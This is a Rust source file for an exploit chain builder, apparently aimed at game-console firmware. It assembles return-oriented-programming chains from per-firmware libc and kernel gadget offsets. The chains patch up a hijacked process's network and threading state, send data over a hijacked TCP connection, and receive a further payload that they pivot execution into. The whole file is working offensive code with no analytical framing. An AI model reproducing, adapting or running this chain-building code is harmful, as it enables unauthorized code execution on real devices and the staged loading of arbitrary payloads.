use crate::firmware::{Firmware, SyncVariant};

use super::pk;

pub struct RopBuilder {
    n: u64,
    lc: u64,
    lk_base: u64,
    base: u64,
    fw: Firmware,
    conn_fd_loc: u64,
    buf: Vec<u8>,
    links: Vec<(usize, usize)>,
    tcp_markers: Vec<(usize, [u8; 8])>,
    has_ending: bool,
}

impl RopBuilder {
    pub fn new(n: u64, lc: u64, lk_base: u64, base_addr: u64, fw: Firmware) -> Self {
        Self {
            n,
            lc,
            lk_base,
            base: base_addr,
            conn_fd_loc: n + super::N_OFF_CONN_FD,
            fw,
            buf: Vec::new(),
            links: Vec::new(),
            tcp_markers: Vec::new(),
            has_ending: false,
        }
    }

    pub fn with_conn_fd_loc(mut self, loc: u64) -> Self {
        self.conn_fd_loc = loc;
        self
    }

    pub fn set_conn_fd_loc(&mut self, loc: u64) {
        self.conn_fd_loc = loc;
    }

    pub fn pos(&self) -> usize {
        self.buf.len()
    }

    pub fn addr(&self, off: usize) -> u64 {
        self.base + off as u64
    }

    fn lc_addr(&self, offset: u64) -> u64 {
        self.lc + offset
    }

    pub fn conn_fd_loc(&self) -> u64 {
        self.conn_fd_loc
    }

    pub fn lk_addr(&self, offset: u64) -> u64 {
        self.lk_base + offset
    }

    pub fn n_addr(&self, offset: u64) -> u64 {
        self.n + offset
    }

    pub fn firmware(&self) -> &Firmware {
        &self.fw
    }

    // ── Primitive emitters ──

    pub fn qw(&mut self, v: u64) {
        self.buf.extend_from_slice(&pk(v));
    }

    pub fn nop(&mut self) {
        let addr = self.lc_addr(self.fw.lc.ret);
        self.qw(addr);
    }

    pub fn pop_rdi(&mut self, v: u64) {
        self.qw(self.lc_addr(self.fw.lc.pop_rdi));
        self.qw(v);
    }

    pub fn pop_rsi(&mut self, v: u64) {
        self.qw(self.lc_addr(self.fw.lc.pop_rsi));
        self.qw(v);
    }

    pub fn pop_rdx(&mut self, v: u64) {
        if let Some(off) = self.fw.lc.pop_rdx {
            self.qw(self.lc_addr(off));
            self.qw(v);
        } else if let Some(off) = self.fw.lc.mov_rdx_rsi {
            self.qw(self.lc_addr(self.fw.lc.pop_rsi));
            self.qw(v);
            self.qw(self.lc_addr(off));
        } else {
            panic!("No RDX-loading gadget for firmware {}", self.fw.version);
        }
    }

    pub fn pop_rcx(&mut self, v: u64) {
        self.qw(self.lc_addr(self.fw.lc.pop_rcx));
        self.qw(v);
    }

    pub fn pop_rax(&mut self, v: u64) {
        self.qw(self.lc_addr(self.fw.lc.pop_rax));
        self.qw(v);
    }

    pub fn store(&mut self) {
        self.qw(self.lc_addr(self.fw.lc.store));
    }

    pub fn pivot(&mut self) {
        self.qw(self.lc_addr(self.fw.lc.pivot));
    }

    pub fn set_args(&mut self, a1: u64, a2: u64, a3: u64, a4: Option<u64>) {
        self.pop_rdi(a1);
        if self.fw.lc.pop_rdx.is_none() {
            self.pop_rdx(a3);
            self.pop_rsi(a2);
        } else {
            self.pop_rsi(a2);
            self.pop_rdx(a3);
        }
        if let Some(v) = a4 {
            self.pop_rcx(v);
        }
    }

    pub fn set_r8(&mut self, value: u64) {
        if let Some(off) = self.fw.lk.mov_r8_rbx_call_r14 {
            let pop_rbx_r14 = self
                .fw
                .lk
                .pop_rbx_r14
                .expect("mov_r8_rbx_call_r14 requires pop_rbx_r14 in LK");
            self.qw(self.lk_addr(pop_rbx_r14));
            self.qw(value);
            self.qw(self.lc_addr(self.fw.lc.pop_rdi));
            self.qw(self.lk_addr(off));
        } else if let Some(off) = self.fw.lc.mov_r8_rbx_call_rax {
            let pop_rbx_r14 = self
                .fw
                .lc
                .pop_rbx_r14
                .expect("mov_r8_rbx_call_rax requires pop_rbx_r14 in LC");
            self.qw(self.lc_addr(pop_rbx_r14));
            self.qw(value);
            self.qw(0);
            self.pop_rax(self.lc_addr(self.fw.lc.pop_rdi));
            self.qw(self.lc_addr(off));
        } else {
            panic!("No R8-loading gadget for firmware {}", self.fw.version);
        }
    }

    // ── Alignment ──

    pub fn align(&mut self) {
        let want_odd = (self.base & 0xF) == 0;
        if ((self.pos() / 8) % 2 == 1) != want_odd {
            self.nop();
        }
    }

    // ── Library calls ──

    pub fn call_lk(&mut self, offset: u64) {
        self.qw(self.lk_addr(offset));
    }

    pub fn call_n(&mut self, offset: u64) {
        self.qw(self.n_addr(offset));
    }

    pub fn notif(&mut self, addr: u64) {
        self.align();
        self.pop_rdi(addr);
        self.call_n(self.fw.sn.sendnotif);
    }

    pub fn notif_slot(&mut self) -> usize {
        self.align();
        let slot = self.pos() + 8;
        self.pop_rdi(0);
        self.call_n(self.fw.sn.sendnotif);
        slot
    }

    pub fn notif_tcp_later(&mut self, tag: [u8; 8]) {
        let slot = self.tcp_send(8);
        self.tcp_markers.push((slot, tag));
    }

    pub fn sleep(&mut self, us: u64) {
        self.align();
        self.pop_rdi(us);
        self.call_n(self.fw.sn.plt_usleep);
    }

    // ── Standard chain phases ──

    pub fn phase0(&mut self) {
        self.pop_rdi(0);
        self.pop_rsi(0);
        self.call_lk(self.fw.lk.pipe2);
        self.pop_rdi(0);
        self.pop_rsi(0);
        self.call_lk(self.fw.lk.pipe2);
        self.repair_net_state();
    }

    pub fn repair_timer_mgr(&mut self) {
        self.pop_rax(0);
        let addr = self.n + self.fw.sn.timer_mgr + 8;
        self.pop_rdi(addr);
        self.store();
    }

    pub fn repair_net_state(&mut self) {
        let n = self.n;
        let sn = self.fw.sn;
        let load = self.lc + self.fw.lc.load_rdi;
        let tmr = sn.timer_mgr;
        let sh = sn.session_head;

        self.pop_rax(0);
        self.pop_rdi(n + tmr + 8);
        self.store();
        self.pop_rdi(n + tmr + 0x10);
        self.store();
        self.pop_rdi(n + tmr + 0x18);
        self.store();
        self.pop_rdi(n + sh);
        self.store();
        self.pop_rdi(n + sh + 8);
        self.store();
        self.pop_rdi(n + 0x50008);
        self.store();
        self.pop_rdi(n + 0x50010);
        self.store();

        let mut off = sh;
        while off < sh + 0x58 {
            self.pop_rdi(n + off);
            self.store();
            off += 8;
        }

        self.pop_rax(n + sn.buf_recv);
        self.pop_rdi(n + sn.data_start);
        self.store();

        match sn.sync_obj {
            SyncVariant::Direct(sync_direct) => {
                let sync_addr = n + sync_direct;
                self.align();
                self.pop_rdi(sync_addr);
                self.qw(n + sn.plt_pthread_mutex_unlock);
                self.align();
                self.pop_rdi(sync_addr);
                self.pop_rsi(1);
                self.qw(n + sn.sync_signal);
            }
            SyncVariant::Ptr(sync_ptr) => {
                self.pop_rdi(n + sync_ptr);
                self.qw(load);

                let unlock_slot = self.pos() + 8;
                self.pop_rdi(0);
                self.store();
                self.align();
                self.set(unlock_slot, self.addr(self.pos() + 8));
                self.pop_rdi(0);
                self.qw(n + sn.plt_pthread_mutex_unlock);

                self.align();
                self.pop_rdi(n + sync_ptr);
                self.qw(load);
                let sig_slot = self.pos() + 8;
                self.pop_rdi(0);
                self.store();
                self.align();
                self.set(sig_slot, self.addr(self.pos() + 8));
                self.pop_rdi(0);
                self.pop_rsi(1);
                self.qw(n + sn.sync_signal);
            }
        }
    }

    // ── Syscall helpers ──

    pub fn call5_lk(&mut self, offset: u64, a1: u64, a2: u64, a3: u64, a4: u64) {
        self.pop_rdi(a1);
        self.pop_rdx(a3);
        self.pop_rsi(a2);
        self.pop_rcx(a4);
        self.call_lk(offset);
    }

    pub fn sysctlbyname_read(&mut self, name_addr: u64, out_addr: u64, lenp_addr: u64) {
        self.align();
        self.call5_lk(self.fw.lk.sysctlbyname, name_addr, out_addr, lenp_addr, 0);
    }

    pub fn sysctlbyname_write(&mut self, name_addr: u64, val_addr: u64) {
        self.align();
        self.set_r8(4);
        self.set_args(name_addr, 0, 0, Some(val_addr));
        self.call_lk(self.fw.lk.sysctlbyname);
    }

    pub fn sysctl_read(&mut self, mib_addr: u64, miblen: u64, out_addr: u64, lenp_addr: u64) {
        self.align();
        self.set_args(mib_addr, miblen, out_addr, Some(lenp_addr));
        self.call_lk(self.fw.lk.__sysctl);
    }

    pub fn ioctl_n(&mut self, fd: u64, request: u64, arg: u64) {
        self.align();
        self.set_args(fd, request, arg, None);
        self.call_n(self.fw.sn.plt_ioctl);
    }

    pub fn aio_multi_wait_mode0(
        &mut self,
        ids_addr: u64,
        nids: u64,
        states_addr: u64,
        timeout_addr: u64,
    ) {
        self.align();
        self.set_r8(timeout_addr);

        const SYS_AIO_MULTI_WAIT: u64 = 0x297;
        self.pop_rax(SYS_AIO_MULTI_WAIT);
        self.set_args(ids_addr, nids, states_addr, Some(0));
        self.qw(self.lk_addr(self.fw.lk.clean_syscall));
    }

    // ── Thread control ──

    pub fn halt(&mut self) -> (usize, usize) {
        let dummy_off = self.pos();
        self.nop();
        self.sleep(0x7FFFFFFF);
        let frame_slot = self.pos() + 8;
        self.pop_rdi(0);
        self.pivot();

        let frame_off = self.zeros(0x40);
        self.set(frame_slot, self.addr(frame_off));
        self.set(frame_off + 0x38, self.addr(dummy_off));
        self.has_ending = true;
        (dummy_off, frame_off)
    }

    pub fn exit_thread(&mut self) {
        const SYS_THR_EXIT: u64 = 431;
        if (self.pos() / 8) % 2 == 0 {
            self.nop();
        }
        self.pop_rax(SYS_THR_EXIT);
        self.pop_rdi(0);
        self.qw(self.lk_addr(self.fw.lk.clean_syscall));
        self.has_ending = true;
    }

    // ── TCP communication ──

    pub fn tcp_send(&mut self, length: u64) -> usize {
        let conn_fd_loc = self.conn_fd_loc;
        self.align();
        let mcpy_dst = self.pos() + 8;
        self.set_args(0, conn_fd_loc, 8, None);
        self.call_n(self.fw.sn.plt_memcpy);

        let tcp_fd = self.target();
        self.pop_rdi(0);
        let buf_slot;
        if self.fw.lc.pop_rdx.is_none() {
            self.pop_rdx(length);
            buf_slot = self.pos() + 8;
            self.pop_rsi(0);
        } else {
            buf_slot = self.pos() + 8;
            self.pop_rsi(0);
            self.pop_rdx(length);
        }
        self.call_lk(self.fw.lk.write);
        self.set(mcpy_dst, self.addr(tcp_fd));
        buf_slot
    }

    pub fn tcp_send_addr(&mut self, addr: u64, length: u64) -> usize {
        let slot = self.tcp_send(length);
        self.set(slot, addr);
        slot
    }

    pub fn reload_loop(
        &mut self,
        dest: u64,
        size: u64,
        conn_fd_loc: Option<u64>,
        pre_pivot_marker: Option<[u8; 8]>,
    ) -> (usize, usize) {
        let conn_fd_loc = conn_fd_loc.unwrap_or(self.conn_fd_loc);

        self.align();
        let mcpy_dst = self.pos() + 8;
        self.set_args(0, conn_fd_loc, 8, None);
        self.call_n(self.fw.sn.plt_memcpy);

        const MSG_WAITALL: u64 = 0x40;
        const SYS_RECVFROM: u64 = 0x1D;

        self.align();
        self.set_r8(0);

        self.pop_rax(SYS_RECVFROM);
        let rd_fd = self.target();
        self.pop_rdi(0);
        let rsi_recv;
        if self.fw.lc.pop_rdx.is_none() {
            self.pop_rdx(size);
            rsi_recv = self.pos() + 8;
            self.pop_rsi(0);
        } else {
            rsi_recv = self.pos() + 8;
            self.pop_rsi(0);
            self.pop_rdx(size);
        }
        self.pop_rcx(MSG_WAITALL);
        self.qw(self.lk_addr(self.fw.lk.clean_syscall));

        if let Some(marker) = pre_pivot_marker {
            self.notif_tcp_later(marker);
        }

        let pivot_slot = self.pos() + 8;
        self.pop_rdi(0);
        self.pivot();

        self.set(mcpy_dst, self.addr(rd_fd));
        self.set(rsi_recv, dest);
        self.set(pivot_slot, dest);
        self.has_ending = true;
        (rsi_recv, pivot_slot)
    }

    pub fn reload_loop_selected(
        &mut self,
        size: u64,
        conn_fd_loc: Option<u64>,
        checkpoint_prefix: Option<&[u8]>,
    ) -> Vec<usize> {
        let mut source_slots = Vec::new();
        let mut dest_slots = Vec::new();

        for i in 0..2 {
            self.align();
            dest_slots.push(self.pos() + 8);
            self.pop_rdi(0);
            if self.fw.lc.pop_rdx.is_none() {
                self.pop_rdx(8);
                source_slots.push(self.pos() + 8);
                self.pop_rsi(0);
            } else {
                source_slots.push(self.pos() + 8);
                self.pop_rsi(0);
                self.pop_rdx(8);
            }
            self.call_n(self.fw.sn.plt_memcpy);
            if let Some(prefix) = checkpoint_prefix {
                let mut tag = [0u8; 8];
                let label = format!("MCPY{} ", i + 1);
                let combined: Vec<u8> = prefix.iter().chain(label.as_bytes()).copied().collect();
                let len = combined.len().min(8);
                tag[..len].copy_from_slice(&combined[..len]);
                self.notif_tcp_later(tag);
            }
        }

        let pre_pivot = checkpoint_prefix.map(|prefix| {
            let mut tag = [0u8; 8];
            let combined: Vec<u8> = prefix.iter().chain(b"PRECV ".iter()).copied().collect();
            let len = combined.len().min(8);
            tag[..len].copy_from_slice(&combined[..len]);
            tag
        });

        let (recv_slot, pivot_slot) = self.reload_loop(0, size, conn_fd_loc, pre_pivot);
        self.set(dest_slots[0], self.addr(recv_slot));
        self.set(dest_slots[1], self.addr(pivot_slot));
        source_slots
    }

    // ── Data placement ──

    pub fn place(&mut self, data: &[u8]) -> usize {
        while self.pos() % 8 != 0 {
            self.buf.push(0);
        }
        let off = self.pos();
        self.buf.extend_from_slice(data);
        while self.pos() % 8 != 0 {
            self.buf.push(0);
        }
        off
    }

    pub fn place_qw(&mut self, v: u64) -> usize {
        while self.pos() % 8 != 0 {
            self.buf.push(0);
        }
        let off = self.pos();
        self.qw(v);
        off
    }

    pub fn zeros(&mut self, n: usize) -> usize {
        while self.pos() % 8 != 0 {
            self.buf.push(0);
        }
        let off = self.pos();
        self.buf.extend(std::iter::repeat(0u8).take(n));
        while self.pos() % 8 != 0 {
            self.buf.push(0);
        }
        off
    }

    // ── Patching ──

    pub fn target(&self) -> usize {
        self.pos() + 8
    }

    pub fn store_slot(&mut self) -> usize {
        let off = self.pos() + 8;
        self.pop_rdi(0);
        self.store();
        off
    }

    pub fn set(&mut self, off: usize, v: u64) {
        self.buf[off..off + 8].copy_from_slice(&v.to_le_bytes());
    }

    pub fn link(&mut self, source: usize, target: usize) {
        self.links.push((source, target));
    }

    // ── Validation ──

    fn validate(&self) -> Result<(), String> {
        if self.buf.len() < 16 {
            return Ok(());
        }
        for i in 0..4.min(self.buf.len() / 8) {
            let qw = u64::from_le_bytes(self.buf[i * 8..i * 8 + 8].try_into().unwrap());
            if qw == 0 {
                continue;
            }
            let chunk = &self.buf[i * 8..i * 8 + 8];
            let n_printable = chunk
                .iter()
                .filter(|&&b| (0x20..=0x7E).contains(&b))
                .count();
            if n_printable >= 5 {
                return Err(format!(
                    "Chain validation: qword {} at offset {:#x} looks like \
                     ASCII data ({:?}), not a gadget",
                    i,
                    i * 8,
                    chunk
                ));
            }
        }
        Ok(())
    }

    // ── Build ──

    pub fn build(mut self, auto_ending: bool) -> Vec<u8> {
        if auto_ending && !self.has_ending {
            self.exit_thread();
        }
        for (slot, tag) in self.tcp_markers.clone() {
            let off = self.place(&tag);
            self.set(slot, self.addr(off));
        }
        for &(s, t) in &self.links.clone() {
            let addr = self.addr(t);
            self.set(s, addr);
        }
        self.validate()
            .unwrap_or_else(|e| panic!("ROP chain validation failed: {e}"));
        self.buf
    }

    pub fn into_buf(self) -> Vec<u8> {
        self.buf
    }
}
